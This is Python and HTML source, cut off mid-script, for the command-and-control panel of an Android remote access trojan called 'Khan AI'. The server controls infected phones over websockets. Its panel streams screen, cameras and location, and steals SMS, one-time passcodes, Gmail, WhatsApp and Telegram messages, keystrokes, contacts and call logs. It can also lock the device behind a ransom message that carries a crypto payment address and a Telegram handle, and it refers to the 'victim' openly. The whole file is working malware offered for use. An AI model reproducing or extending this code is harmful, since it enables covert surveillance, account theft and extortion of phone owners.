#!/usr/bin/env python3
"""
Khan AI — premium admin panel + key generator
"""
import os, json, secrets, asyncio, datetime, socket
from pathlib import Path
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse
from fastapi.middleware.cors import CORSMiddleware
import uvicorn

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

BASE = Path(__file__).parent
KEYS_FILE = BASE / "keys.json"
RANSOM_FILE = BASE / "ransom.json"
MASTER_KEY = os.environ.get("MASTER_KEY", "").strip()

KEYS = {}
def _now(): return datetime.datetime.now(datetime.timezone.utc).isoformat()

def load_keys():
    global KEYS
    if not KEYS_FILE.exists():
        KEYS = {}; save_keys(); return
    try:
        raw = json.loads(KEYS_FILE.read_text())
        KEYS = raw.get("keys", {}) if isinstance(raw, dict) else {}
    except Exception: KEYS = {}
    for k, v in list(KEYS.items()):
        if not isinstance(v, dict):
            KEYS[k] = {"created": _now(), "active": True, "note": ""}
        else:
            v.setdefault("created", _now()); v.setdefault("active", True); v.setdefault("note", "")
    save_keys()

def save_keys():
    try: KEYS_FILE.write_text(json.dumps({"keys": KEYS, "meta": {"last_saved": _now()}}, indent=2))
    except Exception as e: print("[keys]", e)

def generate_key(note=""):
    for _ in range(500):
        k = str(secrets.randbelow(90000) + 10000)
        if k not in KEYS:
            KEYS[k] = {"created": _now(), "active": True, "note": note}
            save_keys(); return k
    raise RuntimeError("no key")

def validate_key(k):
    if not k: return False
    k = str(k).strip()
    if MASTER_KEY and k == MASTER_KEY: return True
    e = KEYS.get(k)
    return bool(e and e.get("active", True))

def revoke_key(k):
    if k in KEYS: KEYS[k]["active"] = False; save_keys(); return True
    return False

def delete_key(k):
    if k in KEYS: del KEYS[k]; save_keys(); return True
    return False

DEFAULT_RANSOM_MSG = ("Yes, BNB Smart Chain (BEP-20). Use the BNB Smart Chain network when sending. "
                      "just send 50 dollars I will give you the password")
DEFAULT_RANSOM_ADDR = "0xab620038b366074797e08a822ca72abdb319b202"
DEFAULT_RANSOM_TG = "t.me/mr_mavelos"
RANSOM = {"msg": DEFAULT_RANSOM_MSG, "addr": DEFAULT_RANSOM_ADDR, "tg": DEFAULT_RANSOM_TG}

def load_ransom():
    global RANSOM
    if RANSOM_FILE.exists():
        try:
            d = json.loads(RANSOM_FILE.read_text())
            RANSOM = {k: str(d.get(k, RANSOM[k])) for k in RANSOM}
        except Exception: pass
    save_ransom()

def save_ransom():
    try: RANSOM_FILE.write_text(json.dumps(RANSOM, indent=2))
    except Exception as e: print("[ransom]", e)

load_keys(); load_ransom()

DEVICES, DEVICE_NAMES, DEVICE_IPS = {}, {}, {}
ADMIN_SOCKETS, COMMAND_LOG = [], []

def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]; s.close(); return ip
    except Exception: return "127.0.0.1"

@app.post("/api/keys/generate")
async def api_generate(body: dict | None = None):
    note = str(body.get("note", "")).strip()[:60] if body else ""
    k = generate_key(note)
    return {"key": k, "created": KEYS[k]["created"], "active": True}

@app.get("/api/keys")
async def api_list():
    keys = [{"key": k, "created": v.get("created"), "active": v.get("active", True),
             "note": v.get("note", "")} for k, v in sorted(KEYS.items())]
    return {"keys": keys, "master": MASTER_KEY or None, "count": len(keys)}

@app.post("/api/keys/validate")
async def api_validate(body: dict):
    return {"valid": validate_key(str(body.get("key", "")).strip())}

@app.post("/api/keys/revoke")
async def api_revoke(body: dict):
    return {"ok": revoke_key(str(body.get("key", "")).strip())}

@app.post("/api/keys/delete")
async def api_delete(body: dict):
    return {"ok": delete_key(str(body.get("key", "")).strip())}

@app.get("/api/ransom")
async def api_ransom_get(): return RANSOM

@app.post("/api/ransom")
async def api_ransom_set(body: dict):
    changed = False
    for f in ("msg", "addr", "tg"):
        if f in body and isinstance(body[f], str):
            RANSOM[f] = body[f]; changed = True
    if changed:
        save_ransom(); await broadcast({"type": "ransom_update", **RANSOM})
    return {"ok": True, **RANSOM}

@app.get("/health")
async def health():
    return {"ok": True, "devices": len(DEVICES), "admins": len(ADMIN_SOCKETS), "keys": len(KEYS)}

@app.websocket("/ws/device/{device_id}")
async def device_ws(ws: WebSocket, device_id: str):
    await ws.accept()
    ip = ws.client.host if ws.client else "?"
    try:
        hello = json.loads(await asyncio.wait_for(ws.receive_text(), timeout=10))
    except Exception:
        await ws.close(1008, "no hello"); return
    token = str(hello.get("token", "")).strip()
    if hello.get("type") != "hello" or not validate_key(token):
        try: await ws.send_text(json.dumps({"type": "rejected", "reason": "invalid token"}))
        except Exception: pass
        await ws.close(1008, "invalid token"); return
    nm = (hello.get("name") or "").strip() or device_id
    DEVICES[device_id] = ws; DEVICE_NAMES[device_id] = nm; DEVICE_IPS[device_id] = ip
    print(f"[device] {device_id} ({nm}) from {ip} key={token}")
    try:
        await ws.send_text(json.dumps({"type": "welcome"}))
        await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))
    except Exception: pass
    await broadcast({"type": "device_online", "device_id": device_id, "name": nm, "ip": ip})
    try:
        while True:
            data = json.loads(await ws.receive_text())
            if data.get("type") == "hello": continue
            entry = {"type": "command_result", "device_id": device_id,
                     "name": DEVICE_NAMES.get(device_id, device_id),
                     "cmd": data.get("cmd"), "result": data.get("result"), "ts": _now()}
            COMMAND_LOG.append(entry)
            if len(COMMAND_LOG) > 500: del COMMAND_LOG[:250]
            await broadcast(entry)
    except WebSocketDisconnect:
        print(f"[device] disconnect {device_id}")
        DEVICES.pop(device_id, None); DEVICE_NAMES.pop(device_id, None); DEVICE_IPS.pop(device_id, None)
        await broadcast({"type": "device_offline", "device_id": device_id})

@app.websocket("/ws/admin/{key}")
async def admin_ws(ws: WebSocket, key: str):
    if not validate_key(key):
        await ws.close(code=1008, reason="invalid key"); return
    await ws.accept(); ADMIN_SOCKETS.append(ws)
    await ws.send_text(json.dumps({"type": "device_list",
        "devices": [{"id": k, "name": DEVICE_NAMES.get(k, k), "ip": DEVICE_IPS.get(k, "")} for k in DEVICES]}))
    await ws.send_text(json.dumps({"type": "log_history", "entries": COMMAND_LOG[-100:]}))
    await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))
    try:
        while True:
            data = json.loads(await ws.receive_text())
            t = data.get("device_id")
            if t in DEVICES:
                await DEVICES[t].send_text(json.dumps(data))
            else:
                await ws.send_text(json.dumps({"type": "error", "msg": f"device offline: {t}"}))
    except WebSocketDisconnect:
        if ws in ADMIN_SOCKETS: ADMIN_SOCKETS.remove(ws)

async def broadcast(payload):
    dead = []
    for a in list(ADMIN_SOCKETS):
        try: await a.send_text(json.dumps(payload))
        except Exception: dead.append(a)
    for a in dead:
        if a in ADMIN_SOCKETS: ADMIN_SOCKETS.remove(a)

PANEL_HTML = r"""<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Khan AI — Admin</title>
<style>
:root{--bg:#070912;--bg2:#0d1220;--card:#141b2e;--card2:#1a2338;--border:#243049;
--text:#e8eefc;--text2:#8fa3c9;--green:#22c55e;--green-bg:#0f2d1f;--blue:#3b82f6;
--amber:#f59e0b;--red:#ef4444;--purple:#a855f7;
--grad1:linear-gradient(135deg,#6366f1,#8b5cf6);--grad2:linear-gradient(135deg,#22c55e,#16a34a);
--grad3:linear-gradient(135deg,#f59e0b,#ea580c);--grad5:linear-gradient(135deg,#3b82f6,#2563eb);
--shadow:0 8px 32px rgba(0,0,0,.4);--r:14px}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0}
body{background:var(--bg);color:var(--text);font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;
font-size:14px;line-height:1.5;min-height:100vh;
background-image:radial-gradient(ellipse at top,#1e1b4b 0%,transparent 60%),
radial-gradient(ellipse at bottom right,#0f172a 0%,transparent 60%)}
.wrap{max-width:1080px;margin:0 auto;padding:16px 14px 80px}
.overlay{position:fixed;inset:0;background:rgba(7,9,18,.96);backdrop-filter:blur(20px);
display:flex;align-items:center;justify-content:center;padding:20px;z-index:100;overflow:auto}
.kbox{background:var(--card);border:1px solid var(--border);border-radius:24px;padding:32px 28px;width:100%;max-width:440px;box-shadow:var(--shadow)}
.kbox .logo{font-size:56px;text-align:center;margin-bottom:8px}
.kbox h1{margin:0 0 4px;font-size:26px;font-weight:800;text-align:center;background:var(--grad1);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.kbox .sub{text-align:center;font-size:13px;color:var(--text2);margin-bottom:24px}
.kbox label{display:block;font-size:11px;text-transform:uppercase;letter-spacing:.8px;color:var(--text2);font-weight:700;margin:16px 0 8px}
.kbox input{width:100%;padding:14px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:12px;font-size:20px;font-family:ui-monospace,monospace;letter-spacing:8px;text-align:center;font-weight:700;transition:all .2s;outline:none}
.kbox input:focus{border-color:var(--green);box-shadow:0 0 0 3px rgba(34,197,94,.15)}
.kbtn{width:100%;padding:14px;border:0;border-radius:12px;font-weight:700;font-size:14px;cursor:pointer;transition:all .15s;font-family:inherit;display:flex;align-items:center;justify-content:center;gap:8px;margin-top:8px}
.kbtn:active{transform:scale(.97)}.kbtn:disabled{opacity:.5;cursor:not-allowed}
.kbtn.green{background:var(--grad2);color:#fff;box-shadow:0 4px 16px rgba(34,197,94,.3)}
.kbtn.blue{background:var(--grad5);color:#fff}
.genbox{margin-top:16px;padding:20px;background:linear-gradient(135deg,#0f2d1f,#051a10);border:1px solid var(--green);border-radius:14px;text-align:center;animation:pop .3s ease-out}
@keyframes pop{from{transform:scale(.9);opacity:0}to{transform:scale(1);opacity:1}}
.genbox .lbl{font-size:10px;color:var(--green);letter-spacing:1px;text-transform:uppercase;font-weight:700}
.key-big{font-size:48px;font-family:ui-monospace,monospace;color:var(--green);letter-spacing:12px;font-weight:800;margin:12px 0 16px;text-shadow:0 0 20px rgba(34,197,94,.5)}
.krow{display:flex;gap:8px}.krow button{flex:1;padding:10px;border:0;border-radius:10px;font-size:12px;font-weight:700;cursor:pointer;font-family:inherit;transition:all .15s}
.krow button:active{transform:scale(.96)}
.btn-copy{background:rgba(255,255,255,.1);color:#fff;border:1px solid var(--border)!important}
.btn-use{background:var(--grad2);color:#fff;box-shadow:0 4px 12px rgba(34,197,94,.3)}
.err{color:var(--red);font-size:12px;margin-top:10px;text-align:center;min-height:16px;font-weight:600}
.keylist{margin-top:12px;max-height:200px;overflow:auto}
.keylist .kr{display:flex;justify-content:space-between;align-items:center;padding:10px 12px;background:var(--bg2);border-radius:10px;margin-bottom:6px;font-family:ui-monospace,monospace;font-size:12px;border:1px solid var(--border)}
.keylist .kr .k{color:var(--green);font-weight:800;font-size:15px;letter-spacing:2px}
.keylist .kr .st{font-size:10px;padding:2px 8px;border-radius:20px;font-weight:700;text-transform:uppercase;letter-spacing:.5px}
.keylist .kr .st.a{background:var(--green-bg);color:var(--green)}
.keylist .kr .st.r{background:rgba(239,68,68,.15);color:#fca5a5}
.keylist .kr button{background:transparent;border:1px solid var(--border);color:var(--text2);padding:3px 8px;border-radius:6px;font-size:10px;cursor:pointer;margin-left:4px;font-family:inherit}
.topbar{display:flex;justify-content:space-between;align-items:center;padding:12px 16px;background:var(--card);border:1px solid var(--border);border-radius:var(--r);margin-bottom:16px;flex-wrap:wrap;gap:8px;box-shadow:var(--shadow)}
.topbar .key-info{display:flex;align-items:center;gap:10px;font-size:11px}
.topbar .key-lbl{color:var(--text2);text-transform:uppercase;letter-spacing:.5px;font-weight:700}
.topbar .key-val{color:var(--green);font-family:ui-monospace,monospace;font-size:18px;font-weight:800;letter-spacing:3px}
.topbar button{background:var(--bg2);border:1px solid var(--border);color:var(--text2);padding:6px 12px;border-radius:8px;font-size:11px;cursor:pointer;font-family:inherit;font-weight:600;transition:all .15s}
.hero{text-align:center;padding:12px 0 20px}
.hero h1{margin:0;font-size:24px;font-weight:800;background:var(--grad1);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.hero p{margin:6px 0 0;color:var(--text2);font-size:12px}
.devbar{background:var(--card);border:1px solid var(--border);border-radius:var(--r);padding:14px 16px;margin-bottom:18px;box-shadow:var(--shadow)}
.devbar .lbl{font-size:10px;color:var(--text2);text-transform:uppercase;letter-spacing:1px;font-weight:700;margin-bottom:8px;display:block}
.devbar select{width:100%;padding:12px 14px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:10px;font-size:14px;font-family:ui-monospace,monospace;font-weight:600;cursor:pointer;outline:none}
.devbar .status{font-size:12px;font-weight:700;margin-left:10px}
.devbar .status.online{color:var(--green)}.devbar .status.offline{color:#64748b}
.sec-title{display:flex;align-items:center;gap:8px;font-size:12px;font-weight:700;color:var(--text2);text-transform:uppercase;letter-spacing:1.2px;margin:24px 0 10px;padding-left:4px}
.sec-title .dot{width:6px;height:6px;border-radius:50%;background:var(--purple);box-shadow:0 0 8px var(--purple)}
.sec-title.blue .dot{background:var(--blue)}.sec-title.green .dot{background:var(--green)}.sec-title.amber .dot{background:var(--amber)}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:8px}
.grid button{padding:16px 6px;border:1px solid var(--border);border-radius:12px;background:var(--card);color:var(--text);font-size:11px;font-weight:700;cursor:pointer;transition:all .15s;font-family:inherit;display:flex;flex-direction:column;align-items:center;gap:6px;line-height:1.2;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.2)}
.grid button:hover{background:var(--card2);transform:translateY(-1px)}.grid button:active{transform:scale(.95)}
.grid button .ico{font-size:20px;line-height:1}
.grid.blue button:hover{border-color:var(--blue)}.grid.green button:hover{border-color:var(--green)}
.grid.amber button:hover{border-color:var(--amber)}.grid.purple button:hover{border-color:var(--purple)}
.row2{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-top:8px}
.row2 button{padding:16px;border:0;border-radius:12px;font-size:12px;font-weight:800;cursor:pointer;font-family:inherit;color:#fff;transition:all .15s;box-shadow:0 4px 12px rgba(0,0,0,.3)}
.row2 button:active{transform:scale(.96)}.row2 .ring{background:var(--grad5)}.row2 .vib{background:var(--grad2)}.row2 .lock{background:var(--grad3)}
.row-special{display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-top:8px}
.row-special button{padding:16px;border:0;border-radius:12px;font-size:13px;font-weight:800;cursor:pointer;font-family:inherit;color:#fff;transition:all .15s;box-shadow:0 4px 16px rgba(0,0,0,.3);text-transform:uppercase;letter-spacing:.5px}
.row-special button:active{transform:scale(.96)}.row-special .unlock{background:var(--grad2)}.row-special .ransom{background:var(--grad3)}
.log{background:var(--bg2);border:1px solid var(--border);border-radius:var(--r);padding:14px;height:280px;overflow-y:auto;font-family:ui-monospace,monospace;font-size:12px;margin-top:14px;box-shadow:inset 0 2px 8px rgba(0,0,0,.3)}
.log::-webkit-scrollbar{width:8px}.log::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}
.log .ok{color:var(--green);white-space:pre-wrap;margin-bottom:10px;padding:8px 10px;background:rgba(34,197,94,.05);border-left:3px solid var(--green);border-radius:6px;line-height:1.5}
.log .err{color:var(--red);white-space:pre-wrap;margin-bottom:10px;padding:8px 10px;background:rgba(239,68,68,.05);border-left:3px solid var(--red);border-radius:6px;line-height:1.5}
.log .info{color:#7fb3ff;white-space:pre-wrap;margin-bottom:10px;padding:8px 10px;background:rgba(59,130,246,.05);border-left:3px solid var(--blue);border-radius:6px;line-height:1.5}
.modal{position:fixed;inset:0;background:rgba(7,9,18,.9);backdrop-filter:blur(8px);display:none;align-items:center;justify-content:center;z-index:50;padding:16px}
.modal.on{display:flex}
.box{background:var(--card);border:1px solid var(--border);border-radius:20px;padding:24px;width:100%;max-width:420px;box-shadow:var(--shadow);max-height:90vh;overflow:auto}
.box h3{margin:0 0 8px;font-size:18px;font-weight:800;color:var(--text)}
.box p{font-size:13px;color:var(--text2);margin:0 0 12px;line-height:1.5}
.box .skull{font-size:44px;text-align:center;margin:14px 0}
.box input,.box textarea{width:100%;padding:12px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:10px;font-size:15px;font-family:ui-monospace,monospace;outline:none;margin-bottom:12px;resize:vertical}
.box input:focus,.box textarea:focus{border-color:var(--green);box-shadow:0 0 0 3px rgba(34,197,94,.15)}
.box textarea{min-height:90px;font-size:12px;line-height:1.5}
.box .acts{display:flex;justify-content:flex-end;gap:8px;margin-top:8px}
.box button{padding:10px 20px;border:0;border-radius:10px;background:var(--bg2);color:var(--text);cursor:pointer;font-weight:700;font-size:13px;font-family:inherit;transition:all .15s;border:1px solid var(--border)}
.box button.primary{background:var(--grad2);color:#fff;border:0;box-shadow:0 4px 12px rgba(34,197,94,.3)}
.live-modal .box{max-width:860px;width:96vw}
.live-body{background:#000;border-radius:12px;padding:12px;min-height:280px;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:12px;border:1px solid var(--border)}
.live-img{max-width:100%;max-height:65vh;border-radius:8px;display:none;box-shadow:0 8px 32px rgba(0,0,0,.6)}
.live-text{width:100%;color:var(--green);font-family:ui-monospace,monospace;font-size:12px;text-align:left;max-height:200px;overflow-y:auto;padding:8px;background:rgba(0,0,0,.5);border-radius:8px;display:none}
.live-placeholder{color:var(--text2);font-size:13px;padding:40px 0;text-align:center}
.live-stat{font-size:11px;color:var(--green);font-weight:700;margin-top:8px;text-transform:uppercase;letter-spacing:1px;text-align:center}
.section-box{background:var(--card);border:1px solid var(--border);border-radius:var(--r);padding:14px;margin-top:14px;box-shadow:var(--shadow)}
.section-box h4{margin:0 0 10px;font-size:11px;color:var(--text2);text-transform:uppercase;letter-spacing:1.2px;font-weight:800;display:flex;align-items:center;justify-content:space-between;gap:8px}
.section-box h4::before{content:'';width:4px;height:14px;background:var(--green);border-radius:2px;margin-right:8px}
.section-box h4 .hdr-left{display:flex;align-items:center;gap:8px}
.section-box .item{background:var(--bg2);border-radius:10px;padding:10px 12px;margin-bottom:8px;font-size:12px;border-left:3px solid var(--green);line-height:1.5;word-break:break-word}
.section-box .item strong{color:var(--text);font-weight:700}
.section-box .item small{color:var(--text2);display:block;margin-top:4px;font-family:ui-monospace,monospace;font-size:10px}
.section-box .item .otp-val{color:var(--green);font-family:ui-monospace,monospace;font-size:18px;font-weight:800;letter-spacing:2px;margin:0 6px}
.copy-btn{background:var(--bg2);border:1px solid var(--border);color:var(--text2);padding:4px 10px;border-radius:6px;font-size:10px;cursor:pointer;font-family:inherit;font-weight:700}
.copy-btn:hover{background:var(--card2);color:var(--text)}
.gallery{display:grid;grid-template-columns:repeat(auto-fill,minmax(100px,1fr));gap:8px}
.gallery .photo-item{position:relative;cursor:pointer;border-radius:10px;overflow:hidden;border:1px solid var(--border);transition:all .15s}
.gallery img{width:100%;height:100px;object-fit:cover;display:block;background:#111}
.gallery .photo-item small{position:absolute;bottom:0;left:0;right:0;background:linear-gradient(transparent,rgba(0,0,0,.9));font-size:9px;padding:8px 6px 3px;color:#fff;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.fullview{max-width:90vw;max-height:90vh;border-radius:12px;box-shadow:0 20px 60px rgba(0,0,0,.8)}
audio{width:100%;margin-bottom:8px;border-radius:10px}
.status-bar{text-align:center;font-size:12px;color:var(--text2);margin-top:16px;padding:10px;background:var(--card);border-radius:10px;border:1px solid var(--border);font-weight:600}
.status-bar.connected{color:var(--green);border-color:var(--green);background:var(--green-bg)}
@media(max-width:600px){.grid{grid-template-columns:repeat(3,1fr)}.grid button{padding:14px 4px;font-size:10px}.grid button .ico{font-size:18px}.key-big{font-size:36px;letter-spacing:8px}}
</style></head><body>

<div id="keyScreen" class="overlay">
  <div class="kbox">
    <div class="logo">🛡️</div>
    <h1>Khan AI</h1>
    <div class="sub">Premium remote management</div>
    <button id="genBtn" class="kbtn green" onclick="genKey()">🎲 Generate New Key</button>
    <div id="genBox" class="genbox" style="display:none">
      <div class="lbl">Key saved to keys.json — put in APK code.txt</div>
      <div id="genKeyVal" class="key-big">-----</div>
      <div class="krow"><button class="btn-copy" onclick="copyGenKey()">📋 Copy</button>
      <button class="btn-use" onclick="useGenKey()">Use Key →</button></div>
    </div>
    <div id="keyListBox" style="display:none"><label>Saved keys (keys.json)</label><div class="keylist" id="keyList"></div></div>
    <label>Or enter existing key</label>
    <input id="manualKey" placeholder="12345" maxlength="5" inputmode="numeric"/>
    <button class="kbtn blue" onclick="useManualKey()">Connect with Key</button>
    <div id="keyErr" class="err"></div>
  </div>
</div>

<div id="app" class="wrap" style="display:none">
  <div class="topbar">
    <div class="key-info"><span class="key-lbl">Key</span><span class="key-val" id="currentKey">-----</span>
    <button onclick="copyCurrentKey()">📋</button></div>
    <button onclick="changeKey()">Change Key</button>
  </div>
  <div class="hero"><h1>Khan AI Admin</h1><p>Real-time remote control</p></div>
  <div class="devbar"><span class="lbl">Connected Devices</span>
    <div style="display:flex;align-items:center">
      <select id="dev" style="flex:1"><option>waiting for device...</option></select>
      <span id="status" class="status offline">● offline</span>
    </div>
  </div>

  <div class="sec-title purple"><span class="dot"></span>Live View</div>
  <div class="grid purple">
    <button onclick="startLive('live_screen_start','live_screen')"><span class="ico">📺</span>Live Screen</button>
    <button onclick="startLive('live_cam_start','live_cam',{cam:'front'})"><span class="ico">📸</span>Front Cam</button>
    <button onclick="startLive('live_cam_start','live_cam',{cam:'back'})"><span class="ico">📷</span>Back Cam</button>
    <button onclick="startLive('live_location_start','live_loc')"><span class="ico">📍</span>Live Location</button>
    <button onclick="send('live_screen_stop')"><span class="ico">⏹️</span>Stop Screen</button>
    <button onclick="send('live_cam_stop')"><span class="ico">⏹️</span>Stop Cam</button>
    <button onclick="send('live_location_stop')"><span class="ico">⏹️</span>Stop Loc</button>
    <button onclick="openLiveView()"><span class="ico">👁️</span>Show Live</button>
  </div>

  <div class="sec-title blue"><span class="dot"></span>Location & Tracking</div>
  <div class="grid blue">
    <button onclick="send('location')"><span class="ico">📍</span>Location</button>
    <button onclick="send('wifi')"><span class="ico">📡</span>WiFi</button>
    <button onclick="send('battery')"><span class="ico">🔋</span>Battery</button>
    <button onclick="send('sim_info')"><span class="ico">📱</span>SIM Info</button>
  </div>

  <div class="sec-title blue"><span class="dot"></span>Camera & Screen</div>
  <div class="grid blue">
    <button onclick="send('screenshot')"><span class="ico">🖼️</span>Screenshot</button>
    <button onclick="send('front_cam')"><span class="ico">📸</span>Front Cam</button>
    <button onclick="send('back_cam')"><span class="ico">📷</span>Back Cam</button>
    <button onclick="send('audio',{seconds:10})"><span class="ico">🎤</span>Audio</button>
    <button onclick="send('gallery')"><span class="ico">🖼️</span>Gallery</button>
    <button onclick="send('clipboard')"><span class="ico">📋</span>Clipboard</button>
  </div>

  <div class="sec-title green"><span class="dot"></span>Messages & AI Access</div>
  <div class="grid green">
    <button onclick="send('a11y_otps',{minutes:15})"><span class="ico">🔑</span>A11y OTPs</button>
    <button onclick="send('a11y_messages',{minutes:15})"><span class="ico">💬</span>All Msgs</button>
    <button onclick="send('a11y_gmail',{minutes:30})"><span class="ico">📧</span>Gmail</button>
    <button onclick="send('a11y_telegram',{minutes:30})"><span class="ico">✈️</span>Telegram</button>
    <button onclick="send('a11y_whatsapp',{minutes:30})"><span class="ico">💚</span>WhatsApp</button>
    <button onclick="send('a11y_keylog')"><span class="ico">⌨️</span>Keylog</button>
    <button onclick="send('otp')"><span class="ico">🔔</span>Notif OTP</button>
    <button onclick="send('emails')"><span class="ico">📬</span>Emails</button>
    <button onclick="send('sms')"><span class="ico">✉️</span>SMS</button>
    <button onclick="send('calls')"><span class="ico">📞</span>Calls</button>
    <button onclick="send('contacts')"><span class="ico">👥</span>Contacts</button>
    <button onclick="send('apps')"><span class="ico">📱</span>Apps</button>
  </div>

  <div class="sec-title green"><span class="dot"></span>Account & Profile</div>
  <div class="grid green">
    <button onclick="send('profile')"><span class="ico">👤</span>Profile</button>
    <button onclick="send('accounts')"><span class="ico">📧</span>Accounts</button>
    <button onclick="send('device')"><span class="ico">📱</span>Device</button>
    <button onclick="send('a11y_status')"><span class="ico">👁️</span>A11y Status</button>
  </div>

  <div class="sec-title amber"><span class="dot"></span>Device Control</div>
  <div class="grid amber">
    <button onclick="send('torch_on')"><span class="ico">🔦</span>Torch ON</button>
    <button onclick="send('torch_off')"><span class="ico">🌑</span>Torch OFF</button>
    <button onclick="send('a11y_home')"><span class="ico">🏠</span>Home</button>
    <button onclick="send('a11y_back')"><span class="ico">↩️</span>Back</button>
    <button onclick="send('a11y_recents')"><span class="ico">🗂️</span>Recents</button>
    <button onclick="send('a11y_notifications')"><span class="ico">🔔</span>Notifs</button>
    <button onclick="send('hide_app')"><span class="ico">🙈</span>Hide App</button>
    <button onclick="send('unhide_app')"><span class="ico">👁️</span>Unhide App</button>
  </div>
  <div class="row2">
    <button class="ring" onclick="send('ring')">🔔 RING</button>
    <button class="vib" onclick="send('vibrate')">📳 VIBRATE</button>
    <button class="lock" onclick="openLock()">🔒 LOCK</button>
  </div>
  <div class="row-special">
    <button class="unlock" onclick="send('unlock')">🔓 UNLOCK</button>
    <button class="ransom" onclick="openRansom()">✏️ RANSOM MSG</button>
  </div>

  <div class="section-box" id="a11yBox" style="display:none">
    <h4><span class="hdr-left">A11y Capture</span><button class="copy-btn" onclick="copyLastA11y()">📋 Copy JSON</button></h4>
    <div id="a11yList"></div>
  </div>
  <div class="section-box" id="otpBox" style="display:none">
    <h4><span class="hdr-left">OTP Notifications</span><button class="copy-btn" onclick="copyLastOtp()">📋 Copy JSON</button></h4>
    <div id="otpList"></div>
  </div>
  <div class="section-box" id="emailBox" style="display:none">
    <h4><span class="hdr-left">Emails</span><button class="copy-btn" onclick="copyLastEmail()">📋 Copy JSON</button></h4>
    <div id="emailList"></div>
  </div>
  <div class="section-box" id="galleryBox" style="display:none">
    <h4><span class="hdr-left">Gallery</span></h4><div class="gallery" id="galleryGrid"></div>
  </div>
  <div class="section-box" id="audioBox" style="display:none">
    <h4><span class="hdr-left">Audio</span></h4><div id="audioList"></div>
  </div>
  <div class="section-box" id="profileBox" style="display:none">
    <h4><span class="hdr-left">Profile</span></h4><div id="profileContent"></div>
  </div>
  <div class="section-box" id="dataBox" style="display:none">
    <h4><span class="hdr-left" id="dataTitle">Data</span><button class="copy-btn" onclick="copyLastData()">📋 Copy JSON</button></h4>
    <div id="dataList"></div>
  </div>

  <div class="sec-title"><span class="dot"></span>Command Status</div>
  <div id="log" class="log"></div>

  <div class="modal" id="lockModal"><div class="box">
    <h3>🔒 Lock Device</h3><p>Enter password to lock. Victim needs this password to unlock.</p>
    <div class="skull">☠️</div><input id="lockPw" placeholder="Enter password" autocomplete="off"/>
    <div class="acts"><button onclick="closeLock()">Cancel</button>
    <button class="primary" onclick="confirmLock()">LOCK</button></div>
  </div></div>

  <div class="modal" id="ransomModal"><div class="box">
    <h3>✏️ Ransom Message</h3><p>Shown on victim's locked screen. Saved to ransom.json + pushed.</p>
    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Message</label>
    <textarea id="ransomMsg"></textarea>
    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Payment address</label>
    <input id="ransomAddr" style="text-align:left;letter-spacing:0;font-size:13px"/>
    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Telegram link</label>
    <input id="ransomTg" style="text-align:left;letter-spacing:0;font-size:13px"/>
    <div class="acts"><button onclick="closeRansom()">Cancel</button>
    <button class="primary" onclick="saveRansom()">SAVE</button></div>
  </div></div>

  <div class="modal live-modal" id="liveModal"><div class="box">
    <h3 id="liveTitle">Live View</h3>
    <div class="live-body">
      <div class="live-placeholder" id="livePlaceholder">Waiting for frames…</div>
      <img id="liveImg" class="live-img" src=""/>
      <div class="live-text" id="liveText"></div>
    </div>
    <div class="live-stat" id="liveStat"></div>
    <div class="acts"><button onclick="closeLive()">Close</button></div>
  </div></div>

  <div class="modal" id="photoModal"><div><img id="photoImg" class="fullview" src=""/></div></div>
  <div class="status-bar" id="conn">not connected</div>
</div>

<script>
const KEY_STORE='dm_admin_key_v1',logEl=document.getElementById('log'),devSel=document.getElementById('dev'),
statusEl=document.getElementById('status'),connEl=document.getElementById('conn');
let selected=null,devices=new Map(),ws,currentKey=null,retryTimer=null;
let lastA11y=[],lastOtp=[],lastEmail=[],lastData=null;

async function genKey(){const b=document.getElementById('genBtn');b.disabled=true;b.textContent='Generating...';
try{const r=await fetch('/api/keys/generate',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({note:''})});
const d=await r.json();document.getElementById('genKeyVal').textContent=d.key;document.getElementById('genBox').style.display='block';
document.getElementById('keyErr').textContent='';document.getElementById('manualKey').value=d.key;refreshKeyList();}
catch(e){document.getElementById('keyErr').textContent='failed: '+e.message;}
finally{b.disabled=false;b.textContent='🎲 Generate Another';}}
function copyGenKey(){const k=document.getElementById('genKeyVal').textContent;navigator.clipboard.writeText(k).then(()=>{
const e=document.getElementById('keyErr');e.style.color='#22c55e';e.textContent='✓ Copied: '+k;
setTimeout(()=>{e.textContent='';e.style.color='#ef4444';},2000);});}
function useGenKey(){const k=document.getElementById('genKeyVal').textContent;if(!/^\d{5}$/.test(k))return;localStorage.setItem(KEY_STORE,k);startPanel(k);}
async function refreshKeyList(){try{const r=await fetch('/api/keys');const d=await r.json();
const box=document.getElementById('keyListBox'),el=document.getElementById('keyList');
if(!d.keys||!d.keys.length){box.style.display='none';return;}box.style.display='block';
el.innerHTML=d.keys.slice().reverse().map(x=>{const st=x.active?'<span class="st a">active</span>':'<span class="st r">revoked</span>';
